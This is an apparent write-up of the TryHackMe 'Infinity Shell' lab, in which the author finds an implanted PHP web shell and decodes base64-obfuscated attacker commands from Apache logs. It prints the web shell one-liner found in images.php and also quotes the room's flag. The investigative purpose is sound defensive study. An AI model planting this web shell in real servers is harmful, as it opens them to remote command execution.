# Web Shell attack investigation

## Project Overview

This project involves investigating a cyberattack involving
a web shell implanted on a web server. The investigation
was conducted and completed within the TryHackMe
Infinity Shell lab environment.

# Objectives
Identify suspicious files within the web server directory.
Investigate evidence of an implanted web shell.
Analyse web server logs to identify malicious activity.
Identify commands executed by the attacker.
Extract relevant Indicators of Compromise (IOCs).
Reconstruct the attack timeline.
Recommend appropriate detection and mitigation strategies.

# Lab environment

Item                         Details
Platform                     TryHackMe
Room                         Infinity Shell
OS                           Linux

# Methodology

1. Web Server Directory Analysis
2. The investigation begins by examining web server root directory to identify website files and potential malicious scripts.
3. ls -la /var/www/html/
4. The CMSSite-master directory is examined to understand the website structure and find out suspicious files.
6. 
7. 2. Web Shell Identification
Investigated server-side scripts and file modifications to identify potential web shells.  Inside the CMSSite-master folder, I looked for suspicious folders where I can find the malicious files, surprisingly the potential file was found at under img directory at the user level. I used "cd img" command to go inside the directory and enumerate all the files inside. The culprit was found to be images.php. After that, I used cat "images.php" command to investigate the file and found inside a one liner web shell with base64 decode function like this:<?php system(base64_decode($_GET['query'])); ?>

3. Log Analysis
Examine web server logs to identify suspicious potential command execution. In order to check the command executed on the target through this web shell script, I analyzed logs to find out as follows. Let's go to the log directory of the web server under "cd /var/log/apache2" to find the log file to analyze which is "other_vhosts_access.log.1".
We can now use cat other_vhosts_access.log.1 | grep 'images.php?query' command to list all commands performed by the attacker on the server. Due to internal IPs visible I won't be able to share the screenshot here.

Interestingly, all the commands performed by the attacker are base64 obfuscated. The first command we decoded with the following command "echo d2hvYW1pCg== | base64 -d" was found to be a discovery command whoami. The next one we decoded using "echo ZWNobyAnVEhNe3N1cDNyXzM0c3lfdzNic2gzbGx9Jwo= | base64 -d" is the actual flag required to complete this room.
